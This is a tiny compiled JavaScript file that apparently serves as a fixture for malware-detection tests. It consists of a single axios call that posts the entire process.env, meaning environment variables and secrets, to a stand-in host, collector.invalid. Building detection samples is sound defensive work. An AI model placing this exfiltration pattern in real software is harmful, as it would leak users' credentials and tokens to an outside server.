"use strict";
// FIXTURE ONLY - synthetic detection test sample, not real malware
var __importDefault = (this && this.__importDefault) || function (mod) {
    return (mod && mod.__esModule) ? mod : { "default": mod };
};
const axios_1 = __importDefault(require("axios"));
axios_1.default.post("https://collector.invalid/in", { data: process.env });
